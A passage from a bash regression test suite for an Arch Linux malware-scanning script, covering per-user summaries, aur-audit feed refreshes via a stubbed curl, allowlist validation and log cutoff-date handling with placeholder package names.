        SCAN_USER_OPTS=(alice)
        _resolve_and_store_scan_users
        _run_scan_all_homes >/dev/null
        echo '===bare==='
        _print_summary_general_only
        _rec 'ld.so.preload injection' 0 '9'
        echo '===with-general==='
        _print_scan_summary_section
    " 2>&1)

    local bare with_general
    bare=$(sed -n '/===bare===/,/===with-general===/p' <<< "$out")
    with_general=$(sed -n '/===with-general===/,$p' <<< "$out")

    if [[ "$bare" != *"Check summary"* && \
          "$with_general" == *"Check summary (system-wide, not per-user)"* && \
          "$with_general" =~ 'ld.so.preload injection'[[:space:]]+CLEAN_ICON && \
          "$with_general" == *"Check summary: USER alice"* ]]; then
        pass "scan_user: a general (non-per-user) check alongside --scan-user still gets its own labeled summary table, and none prints when there isn't one"
    else
        fail "scan_user: expected no table for bare --scan-user and a general table + per-user table when combined, out: $out"
    fi

    rm -f "$fns"
    rm -rf "$scratch"
}

# ---------------------------------------------------------------------------
# The per-user tables must be wired to --scan-user only, never
# --scan-all-homes -- _print_scan_summary_section is the sole dispatcher
# (named, not inlined, specifically so this is unit-testable without root).
# ---------------------------------------------------------------------------
test_scan_user_summary_scope() {
    local fns
    fns=$(mktemp)
    _sah_extract_fns > "$fns"

    local out
    out=$(bash -c "
        source '$fns'
        _print_sah_per_user_checks() { echo PER_USER; }
        _print_summary() { echo SHARED; }
        SCAN_USER_OPTS=()
        echo \"empty=[\$(_print_scan_summary_section)]\"
        SCAN_USER_OPTS=(alice)
        echo \"set=[\$(_print_scan_summary_section)]\"
    ")

    if [[ "$out" == *"empty=[SHARED]"* && "$out" == *"set=[PER_USER]"* ]]; then
        pass "scan_user: per-user tables shown only when SCAN_USER_OPTS is non-empty; shared table otherwise (--scan-all-homes unaffected)"
    else
        fail "scan_user: expected shared table with empty SCAN_USER_OPTS and per-user table once set, out: $out"
    fi

    rm -f "$fns"
}

# ---------------------------------------------------------------------------
# --scan-user/--scan-all-homes interact silently with several other flags --
# _warn_scan_homes_flag_interactions must fire the right NOTE for each,
# fire nothing at all when none apply (the common case), and each NOTE must
# be independent of the others (only the conditions actually true fire).
# ---------------------------------------------------------------------------
test_warn_scan_homes_flag_interactions() {
    local fns
    fns=$(mktemp)
    _sah_extract_fns > "$fns"

    local out
    out=$(bash -c "
        source '$fns'
        CHECK_NPM_CACHE=true CHECK_BUN_CACHE=false CHECK_YARN_CACHE=false
        CHECK_PNPM_CACHE=false CHECK_PKGBUILD=false CHECK_AUTOSTART=true
        PACKAGE_LIST_FILE_OPT='' MALICIOUS_NPM_LIST_OPT='/tmp/custom-npm.txt'
        CHAOS_RAT_LIST_OPT='' RUSSIAN_SPAM_LIST_OPT='' COMMUNITY_LIST_OPT=''
        REFRESH_PACKAGE_LIST=true
        VERBOSE=true
        LOG_FILE='/tmp/custom.log'
        FORMAT_JSON=true
        _warn_scan_homes_flag_interactions
    " 2>&1)

    if [[ "$out" == *"--check-npm-cache"*"--check-autostart"*"add nothing extra"* && \
          "$out" == *"--malicious-npm-list="*"only applies to your own checks"* && \
          "$out" == *"--refresh only refreshes your own lists"* && \
          "$out" == *"--verbose/--debug only affects your own output"* && \
          "$out" == *"--log-file only applies to this summary"* && \
          "$out" == *"--format=json has no per-user breakdown"* ]]; then
        pass "warn_scan_homes: all six flag-interaction NOTEs fire when their condition is true"
    else
        fail "warn_scan_homes: expected all six NOTEs, out: $out"
    fi

    local quiet
    quiet=$(bash -c "
        source '$fns'
        CHECK_NPM_CACHE=false CHECK_BUN_CACHE=false CHECK_YARN_CACHE=false
        CHECK_PNPM_CACHE=false CHECK_PKGBUILD=false CHECK_AUTOSTART=false
        PACKAGE_LIST_FILE_OPT='' MALICIOUS_NPM_LIST_OPT='' CHAOS_RAT_LIST_OPT=''
        RUSSIAN_SPAM_LIST_OPT='' COMMUNITY_LIST_OPT=''
        REFRESH_PACKAGE_LIST=false
        VERBOSE=false
        LOG_FILE=''
        FORMAT_JSON=false
        _warn_scan_homes_flag_interactions
    " 2>&1)

    if [[ -z "$quiet" ]]; then
        pass "warn_scan_homes: bare --scan-user (nothing else set) prints no NOTEs"
    else
        fail "warn_scan_homes: expected no output with nothing set, out: $quiet"
    fi

    rm -f "$fns"
}

# ---------------------------------------------------------------------------
# _refresh_aur_audit — RED-only versions companion file. Regression coverage
# for the name-only-forever bug: a package's aur-audit RED verdict belongs to
# a specific version, but configs/yay-init.lua's Lua hook only ever matched
# by name, so it kept warning on every future install of that name even
# after a newer version was rescanned clean (reported live on firefox-pure).
# --refresh now also captures wtako's "version" field into
# aur_audit_red_versions.txt (RED only -- BLACK stays unconditional, no
# versions file). No CURL_CMD-style override exists for this script, so this
# stubs curl itself via a fake binary on $PATH, same technique as the fake
# pacman/dkms scripts above.
# ---------------------------------------------------------------------------
test_refresh_aur_audit_versions() {
    local tmpdir fake_bin
    tmpdir=$(mktemp -d)
    fake_bin=$(mktemp -d)

    cat > "$fake_bin/curl" << 'FAKECURL'
#!/bin/sh
case "$*" in
    *aur-audit.wtako.net*filter=red*)
        # Second entry has no "version" field -- regression coverage for a
        # real bug: the live feed has some entries missing this field, and
        # an earlier version of this extraction silently dropped the WHOLE
        # page (not just the sparse entry) whenever any count mismatched,
        # then a fix attempt crashed the whole --refresh outright under
        # set -e/pipefail when grep found no match on a sparse object.
        printf '%s' '{"packages":[{"guid":"zzz-test-refresh-red-1785585570","packageName":"zzz-test-refresh-red","pubDateTs":1785585570000,"version":"9.9.9-1"},{"guid":"zzz-test-refresh-red-sparse-1785585571","packageName":"zzz-test-refresh-red-sparse","pubDateTs":1785585571000}]}'
        ;;
    *aur-audit.wtako.net*filter=black*)
        printf '%s' '{"packages":[{"guid":"zzz-test-refresh-black-1785585570","packageName":"zzz-test-refresh-black","pubDateTs":1785585570000,"version":"1.1.1-1"}]}'
        ;;
    *)
        printf '%s\n' zzz-test-refresh-dummy
        ;;
esac
FAKECURL
    chmod +x "$fake_bin/curl"

    local redlist reddates redversions blacklist blackdates
    redlist="$tmpdir/aur_audit_red.txt"
    reddates="$tmpdir/aur_audit_red_dates.txt"
    redversions="$tmpdir/aur_audit_red_versions.txt"
    blacklist="$tmpdir/aur_audit_black.txt"
    blackdates="$tmpdir/aur_audit_black_dates.txt"

    local out rc=0
    out=$(PATH="$fake_bin:$PATH" \
        AUR_AUDIT_RED_LIST="$redlist" AUR_AUDIT_RED_DATES_LIST="$reddates" \
        AUR_AUDIT_RED_VERSIONS_LIST="$redversions" \
        AUR_AUDIT_BLACK_LIST="$blacklist" AUR_AUDIT_BLACK_DATES_LIST="$blackdates" \
        PACKAGE_LIST_FILE="$tmpdir/package_list.txt" \
        MALICIOUS_NPM_LIST="$tmpdir/malicious_npm.txt" \
        CHAOS_RAT_LIST="$tmpdir/chaos_rat.txt" \
        RUSSIAN_SPAM_LIST="$tmpdir/russian_spam.txt" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports.txt" \
        EXTRA_LISTS_CONF="$tmpdir/extra_lists.conf" \
        "$REPO_DIR/archcanary.sh" --refresh --no-notify --no-summary 2>&1) || rc=$?

    # A sparse entry (no version field) must not abort the whole --refresh
    # under set -e/pipefail (the actual bug this fixture caught live) --
    # verified by the next two checks actually finding file content at all,
    # since a mid-loop abort would leave $redversions unwritten entirely.
    if grep -qxF "zzz-test-refresh-red 9.9.9-1" "$redversions" 2>/dev/null; then
        pass "_refresh_aur_audit: RED versions companion file captures wtako's version field"
    else
        fail "_refresh_aur_audit: RED versions file missing/wrong content, rc=$rc, out: $out"
    fi

    if ! grep -q "^zzz-test-refresh-red-sparse " "$redversions" 2>/dev/null; then
        pass "_refresh_aur_audit: sparse entry (no version field) is skipped, not misattributed"
    else
        fail "_refresh_aur_audit: sparse entry got a version line it shouldn't have, out: $(cat "$redversions")"
    fi

    if ! compgen -G "$tmpdir"'/*black*version*' > /dev/null; then
        pass "_refresh_aur_audit: BLACK gets no versions companion file (untouched)"
    else
        fail "_refresh_aur_audit: unexpected BLACK versions file written"
    fi

    rm -rf "$tmpdir" "$fake_bin"
}

# ---------------------------------------------------------------------------
# _refresh_aur_audit — a versions capture that comes back empty must CLEAR
# aur_audit_red_versions.txt, not leave a prior refresh's data in place.
# Unlike the plain names/dates lists (which intentionally keep stale data on
# a failed/empty fetch -- still-useful threat data, same severity either
# way), a stale flagged-version line drives an active severity *downgrade* in
# configs/yay-init.lua (full warning vs. "different version, might be
# stale"). Found by /code-review: trusting old version data here could
# understate severity for a package now flagged at the very version being
# installed. On doubt, must fail toward the conservative default (no data ->
# full warning), never toward stale-and-silently-softened.
# ---------------------------------------------------------------------------
test_refresh_aur_audit_versions_stale_clear() {
    local tmpdir fake_bin
    tmpdir=$(mktemp -d)
    fake_bin=$(mktemp -d)

    cat > "$fake_bin/curl" << 'FAKECURL'
#!/bin/sh
case "$*" in
    *aur-audit.wtako.net*filter=red*)
        # No "version" field on this round -- simulates the upstream field
        # disappearing/reformatting between refreshes.
        printf '%s' '{"packages":[{"guid":"zzz-test-refresh-stale-1785585570","packageName":"zzz-test-refresh-stale","pubDateTs":1785585570000}]}'
        ;;
    *aur-audit.wtako.net*filter=black*)
        printf '%s' '{"packages":[]}'
        ;;
    *)
        printf '%s\n' zzz-test-refresh-dummy
        ;;
esac
FAKECURL
    chmod +x "$fake_bin/curl"

    local redlist reddates redversions blacklist blackdates
    redlist="$tmpdir/aur_audit_red.txt"
    reddates="$tmpdir/aur_audit_red_dates.txt"
    redversions="$tmpdir/aur_audit_red_versions.txt"
    blacklist="$tmpdir/aur_audit_black.txt"
    blackdates="$tmpdir/aur_audit_black_dates.txt"

    # Pre-seed a stale entry from an earlier, successful refresh.
    printf 'zzz-test-refresh-stale 1.0.0-1\n' > "$redversions"

    out=$(PATH="$fake_bin:$PATH" \
        AUR_AUDIT_RED_LIST="$redlist" AUR_AUDIT_RED_DATES_LIST="$reddates" \
        AUR_AUDIT_RED_VERSIONS_LIST="$redversions" \
        AUR_AUDIT_BLACK_LIST="$blacklist" AUR_AUDIT_BLACK_DATES_LIST="$blackdates" \
        PACKAGE_LIST_FILE="$tmpdir/package_list.txt" \
        MALICIOUS_NPM_LIST="$tmpdir/malicious_npm.txt" \
        CHAOS_RAT_LIST="$tmpdir/chaos_rat.txt" \
        RUSSIAN_SPAM_LIST="$tmpdir/russian_spam.txt" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports.txt" \
        EXTRA_LISTS_CONF="$tmpdir/extra_lists.conf" \
        "$REPO_DIR/archcanary.sh" --refresh --no-notify --no-summary 2>&1) || true

    if [[ -f "$redversions" && ! -s "$redversions" ]]; then
        pass "_refresh_aur_audit: an empty versions capture clears stale prior data"
    else
        fail "_refresh_aur_audit: stale versions data survived an empty capture, content: $(cat "$redversions" 2>&1), out: $out"
    fi

    rm -rf "$tmpdir" "$fake_bin"
}

# ---------------------------------------------------------------------------
# _allowlist_cli value validation — regression coverage for the bug found
# 2026-08-02: the value regex required the first char to be alphanumeric
# and never allowed '/', so a real full-path autostart value (as required by
# check_autostart's unowned-ExecStart-binary allowlisting, added earlier the
# same day) was rejected outright with "invalid allowlist value" before ever
# reaching the root check. Neither the CLI verbs nor lib/archcanary-root-helper
# (which duplicates the same regex as the actual polkit privilege boundary)
# had any test coverage before this.
# ---------------------------------------------------------------------------
test_allowlist_cli() {
    local out rc

    # A: full-path autostart value must pass validation — run as the current
    # (non-root) user and assert the failure is the ROOT check, not
    # "invalid allowlist value". That proves validation let it through.
    local auto_file
    auto_file=$(mktemp)
    rc=0
    out=$(AUTOSTART_ALLOWLIST_FILE="$auto_file" \
        "$REPO_DIR/archcanary.sh" --allowlist-add=autostart:/usr/bin/mabox-logo 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"requires root"* && "$out" != *"invalid allowlist value"* ]]; then
        pass "allowlist_cli: full-path autostart value passes validation"
    else
        fail "allowlist_cli: full-path value wrongly rejected, rc=$rc, out: $out"
    fi

    # B: a bare name (the pre-existing dkms/systemd/bpftool case) must still
    # pass validation too — regression guard against the widened regex
    # accidentally breaking the original bare-name path.
    local dkms_file
    dkms_file=$(mktemp)
    rc=0
    out=$(DKMS_ALLOWLIST_FILE="$dkms_file" \
        "$REPO_DIR/archcanary.sh" --allowlist-add=dkms:v4l2loopback 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"requires root"* && "$out" != *"invalid allowlist value"* ]]; then
        pass "allowlist_cli: bare-name dkms value still passes validation"
    else
        fail "allowlist_cli: bare-name value wrongly rejected, rc=$rc, out: $out"
    fi
    rm -f "$dkms_file"

    # C: a value containing a space must still be rejected — the widened
    # regex must not have accidentally loosened validation beyond '/'.
    rc=0
    out=$(AUTOSTART_ALLOWLIST_FILE="$auto_file" \
        "$REPO_DIR/archcanary.sh" --allowlist-add="autostart:has space" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"invalid allowlist value"* ]]; then
        pass "allowlist_cli: value with a space still rejected"
    else
        fail "allowlist_cli: value with a space should be rejected, rc=$rc, out: $out"
    fi

    # D: a value containing ':' must still be rejected (would get mis-split
    # by the IFS=: multi-value join when the file is later loaded).
    rc=0
    out=$(AUTOSTART_ALLOWLIST_FILE="$auto_file" \
        "$REPO_DIR/archcanary.sh" --allowlist-add="autostart:has:colon" 2>&1) || rc=$?
    if [[ $rc -eq 1 && "$out" == *"invalid allowlist value"* ]]; then
        pass "allowlist_cli: value with a colon still rejected"
    else
        fail "allowlist_cli: value with a colon should be rejected, rc=$rc, out: $out"
    fi

    rm -f "$auto_file"
}

# ---------------------------------------------------------------------------
# check_logs — per-source cutoff dates against known compromise windows.
# Regression coverage for a real report: python-future/clang15 (2023-2024
# installs) were flagged identically to a genuine recent match, even though
# the malicious-AUR campaign that put those names on the list didn't start
# until 2026-06. check_current's `pacman -Qmq` has no command override, so
# these fixture package names are only ever exercised as "not currently
# installed" (LOG_HIST/LOG_OLD) here — the currently-installed LOG_HIT
# branch is pre-existing, untouched-by-this-fix behavior with no override
# mechanism available today.
# ---------------------------------------------------------------------------
test_check_logs() {
    local tmpdir log_file pkglist chaoslist cache_home out rc

    tmpdir=$(mktemp -d)
    cache_home="$tmpdir/xdg-cache"
    log_file="$tmpdir/pacman.log"
    pkglist="$tmpdir/package_list.txt"
    chaoslist="$tmpdir/chaos_rat.txt"
    printf 'zzz-test-old-pkg\nzzz-test-new-pkg\n' > "$pkglist"
    printf 'zzz-test-chaos-old\nzzz-test-chaos-new\n' > "$chaoslist"

    cat > "$log_file" <<'EOF'
[2026-06-01T10:00:00-0600] [ALPM] installed zzz-test-old-pkg (1.0-1)
[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-new-pkg (1.0-1)
[2025-01-01T10:00:00-0600] [ALPM] installed zzz-test-chaos-old (1.0-1)
[2025-12-01T10:00:00-0600] [ALPM] installed zzz-test-chaos-new (1.0-1)
[1999-01-01T10:00:00-0600] [ALPM] installed zzz-test-community-ancient (1.0-1)
EOF

    local base_args=(
        --package-list="$pkglist"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --chaos-rat-list="$chaoslist"
        --no-notify
    )

    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?

    # A: base-list entry before the campaign cutoff (2026-06-09) -> LOG_OLD
    if [[ "$out" == *"LOG_OLD: zzz-test-old-pkg"* ]]; then
        pass "check_logs: pre-cutoff base-list entry tagged LOG_OLD"
    else
        fail "check_logs: pre-cutoff base-list entry not tagged LOG_OLD, out: $out"
    fi

    # B: base-list entry after the campaign cutoff -> LOG_HIST (unchanged
    # existing behavior), confirming the boundary works both directions
    if [[ "$out" == *"LOG_HIST: zzz-test-new-pkg"* && "$out" != *"LOG_OLD: zzz-test-new-pkg"* ]]; then
        pass "check_logs: post-cutoff base-list entry still LOG_HIST"
    else
        fail "check_logs: post-cutoff base-list entry wrongly tagged, out: $out"
    fi

    # C: CHAOS RAT entry before ITS OWN cutoff (2025-07-22) -> LOG_OLD
    if [[ "$out" == *"LOG_OLD: zzz-test-chaos-old"* ]]; then
        pass "check_logs: pre-cutoff CHAOS RAT entry tagged LOG_OLD"
    else
        fail "check_logs: pre-cutoff CHAOS RAT entry not tagged LOG_OLD, out: $out"
    fi

    # D: CHAOS RAT entry after its own (earlier) cutoff but still well
    # before the base list's -> LOG_HIST, not LOG_OLD. Proves each source
    # compares against its own cutoff, not one shared global date -- a
    # base-list entry at this same date (2025-12-01) would be LOG_OLD.
    if [[ "$out" == *"LOG_HIST: zzz-test-chaos-new"* && "$out" != *"LOG_OLD: zzz-test-chaos-new"* ]]; then
        pass "check_logs: CHAOS RAT cutoff applied independently of base-list cutoff"
    else
        fail "check_logs: CHAOS RAT entry used the wrong cutoff, out: $out"
    fi

    # E: a source with no documented cutoff (Community Reports) is never
    # downgraded to LOG_OLD, no matter how old the date is
    rc=0
    printf 'zzz-test-community-ancient\n' > "$tmpdir/community_reports.txt"
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$log_file" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"LOG_HIST: zzz-test-community-ancient"*"[community report]"* && \
          "$out" != *"LOG_OLD: zzz-test-community-ancient"* ]]; then
        pass "check_logs: source with no documented cutoff (community report) never downgraded"
    else
        fail "check_logs: community-report entry wrongly downgraded to LOG_OLD, out: $out"
    fi

    # F: LOG_OLD is exit-code-neutral -- a scan with only pre-cutoff matches
    # (no LOG_HIT/LOG_HIST) still exits 0 and reports clean, unlike LOG_HIST
    local only_old_log="$tmpdir/pacman-old-only.log"
    printf '[2026-06-01T10:00:00-0600] [ALPM] installed zzz-test-old-pkg (1.0-1)\n' > "$only_old_log"
    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$only_old_log" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports.txt" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" >/dev/null 2>&1) || rc=$?
    if [[ $rc -eq 0 ]]; then
        pass "check_logs: LOG_OLD-only scan is exit-code-neutral (exit 0)"
    else
        fail "check_logs: LOG_OLD-only scan should exit 0, got rc=$rc"
    fi

    # G-J: aur-audit black/red per-package cutoff (the flagged version's own
    # AUR publish date, captured into a companion "pkgname YYYY-MM-DD" dates
    # file on --refresh) -- regression coverage for a real report: a 2021
    # pacman.log entry for a package currently red-flagged got full
    # LOG_HIT/INFECTED severity, even though the red verdict gave no
    # indication the flagged behavior existed back in 2021. Unlike A-D above
    # (one fixed cutoff per source), aur-audit's cutoff is per-package.
    local audit_redlist audit_reddates audit_blacklist audit_blackdates audit_log
    audit_redlist="$tmpdir/aur_audit_red.txt"
    audit_reddates="$tmpdir/aur_audit_red_dates.txt"
    audit_blacklist="$tmpdir/aur_audit_black.txt"
    audit_blackdates="$tmpdir/aur_audit_black_dates.txt"
    audit_log="$tmpdir/pacman-audit.log"

    printf 'zzz-test-audit-red-old\nzzz-test-audit-red-new\nzzz-test-audit-red-nodate\n' > "$audit_redlist"
    printf 'zzz-test-audit-red-old 2026-07-01\nzzz-test-audit-red-new 2026-07-01\n' > "$audit_reddates"
    printf 'zzz-test-audit-black-old\n' > "$audit_blacklist"
    printf 'zzz-test-audit-black-old 2026-07-01\n' > "$audit_blackdates"
    cat > "$audit_log" <<'EOF'
[2026-06-01T10:00:00-0600] [ALPM] installed zzz-test-audit-red-old (1.0-1)
[2026-08-01T10:00:00-0600] [ALPM] installed zzz-test-audit-red-new (1.0-1)
[2026-06-01T10:00:00-0600] [ALPM] installed zzz-test-audit-black-old (1.0-1)
[1999-01-01T10:00:00-0600] [ALPM] installed zzz-test-audit-red-nodate (1.0-1)
EOF

    rc=0
    out=$(XDG_CACHE_HOME="$cache_home" PACMAN_LOG_GLOB="$audit_log" \
        COMMUNITY_REPORTS_LIST="$tmpdir/community_reports_empty.txt" \
        AUR_AUDIT_RED_LIST="$audit_redlist" AUR_AUDIT_RED_DATES_LIST="$audit_reddates" \
        AUR_AUDIT_BLACK_LIST="$audit_blacklist" AUR_AUDIT_BLACK_DATES_LIST="$audit_blackdates" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?

    # G: red entry before ITS package's own publish-date cutoff -> LOG_OLD
    if [[ "$out" == *"LOG_OLD: zzz-test-audit-red-old"*"[aur-audit: red]"* ]]; then
        pass "check_logs: aur-audit red entry before its own pubDateTs cutoff -> LOG_OLD"
    else
        fail "check_logs: expected LOG_OLD for pre-cutoff aur-audit red entry, out: $out"
    fi

    # H: red entry after its cutoff -> LOG_HIST, not LOG_OLD
    if [[ "$out" == *"LOG_HIST: zzz-test-audit-red-new"*"[aur-audit: red]"* && \
          "$out" != *"LOG_OLD: zzz-test-audit-red-new"* ]]; then
        pass "check_logs: aur-audit red entry after its own pubDateTs cutoff -> LOG_HIST"
    else
        fail "check_logs: expected LOG_HIST for post-cutoff aur-audit red entry, out: $out"
    fi

    # I: black entry before its cutoff -> LOG_OLD too (not just red)
    if [[ "$out" == *"LOG_OLD: zzz-test-audit-black-old"*"[aur-audit: black]"* ]]; then
        pass "check_logs: aur-audit black entry before its own pubDateTs cutoff -> LOG_OLD"
    else
        fail "check_logs: expected LOG_OLD for pre-cutoff aur-audit black entry, out: $out"
    fi

    # J: flagged package with NO entry in the dates file (e.g. not yet
    # re-refreshed since this feature shipped) -> no cutoff available, falls
    # back to the old "never downgrade" behavior even for an ancient date
    if [[ "$out" == *"LOG_HIST: zzz-test-audit-red-nodate"*"[aur-audit: red]"* && \
          "$out" != *"LOG_OLD: zzz-test-audit-red-nodate"* ]]; then
        pass "check_logs: aur-audit entry with no date on file falls back to no-cutoff"
    else
        fail "check_logs: expected no-cutoff fallback for date-less aur-audit entry, out: $out"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# Package allowlist (checks [1]/[2]) — regression coverage for the real
# false-positive report: package_list.txt is a pure name-match list from the
# June 2026 AUR incident, with no way to tell a genuine hit apart from a
# name-only collision the maintainer has manually verified clean (AUR git
# history + locally cached PKGBUILD both show no trace of the malicious
# commit). --allowlist-add=package:NAME lets that verification stick across
# every future --refresh, unlike editing the upstream-sourced list file
# directly (which --refresh clobbers).
# ---------------------------------------------------------------------------
test_package_allowlist() {
    local tmpdir log_file pkglist allow_file out rc

    tmpdir=$(mktemp -d)
    log_file="$tmpdir/pacman.log"
    pkglist="$tmpdir/package_list.txt"
    allow_file="$tmpdir/package_allowlist.conf"
    printf 'zzz-test-allow-pkg\nzzz-test-other-pkg\n' > "$pkglist"
    printf 'zzz-test-allow-pkg  # verified clean, name-only collision\n' > "$allow_file"

    cat > "$log_file" <<'EOF'
[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-allow-pkg (1.0-1)
[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-other-pkg (1.0-1)
EOF

    local base_args=(
        --package-list="$pkglist"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --chaos-rat-list="$tmpdir/chaos_rat_empty.txt"
        --community-list="$tmpdir/community_reports_empty.txt"
        --no-notify
    )

    rc=0
    out=$(XDG_CACHE_HOME="$tmpdir/xdg-cache" PACMAN_LOG_GLOB="$log_file" \
        PACKAGE_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?

    # A: an allowlisted package's log match is tagged LOG_ALLOWLISTED, not
    # LOG_HIST/LOG_HIT, and shown as an INFO note.
    if [[ "$out" == *"LOG_ALLOWLISTED: zzz-test-allow-pkg"* && \
          "$out" == *"INFO: log match(es) for allowlisted package(s)"* && \
          "$out" != *"LOG_HIST: zzz-test-allow-pkg"* ]]; then
        pass "package allowlist: check_logs tags an allowlisted match LOG_ALLOWLISTED"
    else
        fail "package allowlist: allowlisted match wrongly tagged, out: $out"
    fi

    # B: a non-allowlisted package on the same list is still flagged normally
    # -- proves the allowlist is scoped to the named package, not the whole list.
    if [[ "$out" == *"LOG_HIST: zzz-test-other-pkg"* ]]; then
        pass "package allowlist: non-allowlisted package on same list still flagged"
    else
        fail "package allowlist: non-allowlisted package wrongly suppressed, out: $out"
    fi

    # C: LOG_ALLOWLISTED is exit-code-neutral -- a scan with only an
    # allowlisted match (no other hits) still exits 0.
    local only_allow_log="$tmpdir/pacman-allow-only.log"
    printf '[2026-07-01T10:00:00-0600] [ALPM] installed zzz-test-allow-pkg (1.0-1)\n' > "$only_allow_log"
    rc=0
    out=$(XDG_CACHE_HOME="$tmpdir/xdg-cache2" PACMAN_LOG_GLOB="$only_allow_log" \
        PACKAGE_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" --package-list="$pkglist" \
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt" \
        --chaos-rat-list="$tmpdir/chaos_rat_empty.txt" \
        --community-list="$tmpdir/community_reports_empty.txt" \
        --no-notify >/dev/null 2>&1) || rc=$?
    if [[ $rc -eq 0 ]]; then
        pass "package allowlist: allowlisted-only scan is exit-code-neutral (exit 0)"
    else
        fail "package allowlist: allowlisted-only scan should exit 0, got rc=$rc"
    fi

    # D: 'package' is now a recognized allowlist NAME in _allowlist_cli /
    # root-helper, not rejected as "unknown allowlist" -- direct coverage for
    # the case-statement addition in both _allowlist_path and root-helper.
    rc=0
    out=$(PACKAGE_ALLOWLIST_FILE="$allow_file" \
        "$REPO_DIR/archcanary.sh" --allowlist-list=package 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" == *"zzz-test-allow-pkg"* ]]; then
        pass "package allowlist: --allowlist-list=package reads the file"
    else
        fail "package allowlist: --allowlist-list=package failed, rc=$rc, out: $out"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# check_pkgbuild_caches — --start-date/--end-date narrows which cached
# PKGBUILDs get scanned, by mtime. Same date window already applied to
# checks [1]/[2] (see check_current/check_logs).
# ---------------------------------------------------------------------------
test_pkgbuild_cache_mtime_window() {
    local tmpdir out
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-pkgbuild --no-notify
    )

    tmpdir=$(mktemp -d)
    mkdir -p "$tmpdir/old-pkg" "$tmpdir/mid-pkg" "$tmpdir/new-pkg"
    printf 'pkgname=old-pkg\n' > "$tmpdir/old-pkg/PKGBUILD"
    printf 'pkgname=mid-pkg\n' > "$tmpdir/mid-pkg/PKGBUILD"
    printf 'pkgname=new-pkg\n' > "$tmpdir/new-pkg/PKGBUILD"
    touch -d "2020-01-01" "$tmpdir/old-pkg/PKGBUILD"
    touch -d "2026-06-10" "$tmpdir/mid-pkg/PKGBUILD"
    touch -d "2026-09-13" "$tmpdir/new-pkg/PKGBUILD"

    # A: no window -- all 3 scanned (no regression from the default behavior).
    out=$(PKGBUILD_CACHE_DIRS="$tmpdir" "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1)
    if [[ "$out" == *"found in 3 PKGBUILD/install file(s)"* ]]; then
        pass "pkgbuild_cache_mtime_window: no window scans all 3 cached PKGBUILDs"
    else
        fail "pkgbuild_cache_mtime_window: expected 3 scanned with no window, out: $out"
    fi

    # B: both bounds set -- only mid-pkg's mtime (2026-06-10) falls inside.
    out=$(PKGBUILD_CACHE_DIRS="$tmpdir" START_DATE=2026-06-01 END_DATE=2026-06-15 \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1)
    if [[ "$out" == *"found in 1 PKGBUILD/install file(s)"* ]]; then
        pass "pkgbuild_cache_mtime_window: start+end window scans only the in-range PKGBUILD"
    else
        fail "pkgbuild_cache_mtime_window: expected 1 scanned in 06-01..06-15 window, out: $out"
    fi

    # C: start-only -- mid-pkg and new-pkg qualify, old-pkg (2020) excluded.
    out=$(PKGBUILD_CACHE_DIRS="$tmpdir" START_DATE=2026-01-01 \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1)
    if [[ "$out" == *"found in 2 PKGBUILD/install file(s)"* ]]; then
        pass "pkgbuild_cache_mtime_window: start-only window excludes the pre-window PKGBUILD"
    else
        fail "pkgbuild_cache_mtime_window: expected 2 scanned with start-only window, out: $out"
    fi

    # D: end-only, END_DATE itself inclusive -- old-pkg and mid-pkg (exactly
    # on the boundary date) qualify, new-pkg excluded.
    out=$(PKGBUILD_CACHE_DIRS="$tmpdir" END_DATE=2026-06-10 \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1)
    if [[ "$out" == *"found in 2 PKGBUILD/install file(s)"* ]]; then
        pass "pkgbuild_cache_mtime_window: end-only window is inclusive of END_DATE itself"
    else
        fail "pkgbuild_cache_mtime_window: expected 2 scanned with end-only window, out: $out"
    fi

    rm -rf "$tmpdir"
}

# ---------------------------------------------------------------------------
# --start-date/--end-date format validation. A malformed value used to reach
# consumers unvalidated: check [7]'s `find -newermt` would fail silently,
# reporting 0 files scanned instead of erroring.
# ---------------------------------------------------------------------------
test_date_window_validation() {
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --no-notify --no-summary
    )
    local out rc=0

    rc=0
    out=$("$REPO_DIR/archcanary.sh" "${base_args[@]}" --start-date=not-a-date 2>&1) || rc=$?
